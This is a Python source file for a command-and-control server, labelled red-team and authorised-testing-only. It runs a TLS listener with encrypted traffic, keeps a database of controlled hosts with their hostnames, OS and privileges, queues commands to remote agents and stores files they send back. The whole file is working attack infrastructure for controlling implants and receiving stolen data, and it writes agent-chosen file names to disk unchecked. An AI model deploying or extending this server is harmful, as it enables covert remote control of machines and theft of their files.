import asyncio
import ssl
import json
import sqlite3
import os
import base64
from datetime import datetime
from cryptography.fernet import Fernet

class AdvancedC2:
    def __init__(self, host='0.0.0.0', port=8443):
        self.host = host
        self.port = port
        self.agents = {}
        self.command_queue = asyncio.Queue()
        self.encryption_key = Fernet.generate_key()
        self.fernet = Fernet(self.encryption_key)
        self.setup_database()
    
    def setup_database(self):
        self.conn = sqlite3.connect('c2_database.db', check_same_thread=False)
        cursor = self.conn.cursor()
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS agents (
                id TEXT PRIMARY KEY,
                hostname TEXT,
                os TEXT,
                first_seen TEXT,
                last_seen TEXT,
                privileges INTEGER,
                status TEXT
            )
        ''')
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS commands (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                agent_id TEXT,
                command TEXT,
                timestamp TEXT,
                result TEXT
            )
        ''')
        self.conn.commit()
    
    async def handle_agent(self, reader, writer):
        try:
            encrypted_data = await reader.read(1024)
            handshake = self.fernet.decrypt(encrypted_data).decode()
            agent_info = json.loads(handshake)
            agent_id = agent_info['agent_id']
            
            self.agents[agent_id] = {
                'writer': writer,
                'reader': reader,
                'info': agent_info,
                'first_seen': datetime.now(),
                'last_seen': datetime.now(),
                'active': True
            }
            
            self.update_agent_database(agent_id, agent_info)
            print(f"[+] Advanced agent: {agent_id}")
            print(f"    Host: {agent_info.get('hostname', 'Unknown')}")
            
            await self.advanced_command_loop(agent_id, reader, writer)
            
        except Exception as e:
            print(f"[-] Agent error: {e}")
        finally:
            await self.cleanup_agent(agent_id)
    
    def update_agent_database(self, agent_id, agent_info):
        cursor = self.conn.cursor()
        cursor.execute('''
            INSERT OR REPLACE INTO agents 
            (id, hostname, os, first_seen, last_seen, privileges, status)
            VALUES (?, ?, ?, ?, ?, ?, ?)
        ''', (
            agent_id,
            agent_info.get('hostname', 'Unknown'),
            agent_info.get('os', 'Unknown'),
            datetime.now().isoformat(),
            datetime.now().isoformat(),
            1 if agent_info.get('privileges', False) else 0,
            'Active'
        ))
        self.conn.commit()
    
    async def advanced_command_loop(self, agent_id, reader, writer):
        while True:
            try:
                if not self.command_queue.empty():
                    task = await self.command_queue.get()
                    if task['agent_id'] == agent_id:
                        await self.send_encrypted_command(agent_id, task['command'])
                
                data = await asyncio.wait_for(reader.read(8192), timeout=60.0)
                if data:
                    await self.handle_agent_response(agent_id, data)
                
                self.agents[agent_id]['last_seen'] = datetime.now()
                self.update_last_seen(agent_id)
                
            except asyncio.TimeoutError:
                continue
            except Exception as e:
                print(f"[-] Command loop error: {e}")
                break
    
    async def send_encrypted_command(self, agent_id, command):
        if agent_id in self.agents and self.agents[agent_id]['active']:
            writer = self.agents[agent_id]['writer']
            encrypted_command = self.fernet.encrypt(json.dumps(command).encode())
            writer.write(encrypted_command)
            await writer.drain()
            print(f"[+] Sent to {agent_id}: {command}")
            self.log_command(agent_id, command)
    
    async def handle_agent_response(self, agent_id, data):
        try:
            decrypted_data = self.fernet.decrypt(data).decode()
            response = json.loads(decrypted_data)
            print(f"[+] Response from {agent_id}: {response.get('success', False)}")
            
            if 'file_data' in response:
                self.save_downloaded_file(response)
            
            self.log_command_result(agent_id, response)
            
        except Exception as e:
            print(f"[-] Response error: {e}")
    
    def save_downloaded_file(self, response):
        try:
            file_data = base64.b64decode(response['file_data'])
            filename = response.get('file_name', 'downloaded_file')
            with open(f"downloads/{filename}", 'wb') as f:
                f.write(file_data)
            print(f"[+] File saved: downloads/{filename}")
        except Exception as e:
            print(f"[-] File error: {e}")
    
    def log_command(self, agent_id, command):
        cursor = self.conn.cursor()
        cursor.execute(
            'INSERT INTO commands (agent_id, command, timestamp) VALUES (?, ?, ?)',
            (agent_id, json.dumps(command), datetime.now().isoformat())
        )
        self.conn.commit()
    
    def log_command_result(self, agent_id, result):
        cursor = self.conn.cursor()
        cursor.execute(
            'UPDATE commands SET result = ? WHERE agent_id = ? AND timestamp = (SELECT MAX(timestamp) FROM commands WHERE agent_id = ?)',
            (json.dumps(result), agent_id, agent_id)
        )
        self.conn.commit()
    
    def update_last_seen(self, agent_id):
        cursor = self.conn.cursor()
        cursor.execute(
            'UPDATE agents SET last_seen = ? WHERE id = ?',
            (datetime.now().isoformat(), agent_id)
        )
        self.conn.commit()
    
    async def task_agent(self, agent_id, command):
        task = {
            'agent_id': agent_id,
            'command': command,
            'timestamp': datetime.now().isoformat()
        }
        await self.command_queue.put(task)
    
    async def cleanup_agent(self, agent_id):
        if agent_id in self.agents:
            self.agents[agent_id]['active'] = False
            cursor = self.conn.cursor()
            cursor.execute('UPDATE agents SET status = ? WHERE id = ?', ('Offline', agent_id))
            self.conn.commit()
            try:
                writer = self.agents[agent_id]['writer']
                writer.close()
                await writer.wait_closed()
            except:
                pass
            print(f"[-] Agent {agent_id} disconnected")
    
    async def start_server(self):
        ssl_context = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
        ssl_context.check_hostname = False
        ssl_context.verify_mode = ssl.CERT_NONE
        ssl_context.load_cert_chain('server.crt', 'server.key')
        
        os.makedirs('downloads', exist_ok=True)
        
        server = await asyncio.start_server(
            self.handle_agent,
            self.host,
            self.port,
            ssl=ssl_context
        )
        
        print(f"[+] Advanced C2 Server on {self.host}:{self.port}")
        print("[+] Features: Encryption, Database, File Transfer")
        
        async with server:
            await server.serve_forever()

async def main():
    print("ADVANCED RED TEAM C2 SERVER")
    print("FOR AUTHORIZED TESTING ONLY")
    c2 = AdvancedC2()
    await c2.start_server()

if __name__ == "__main__":
    asyncio.run(main())
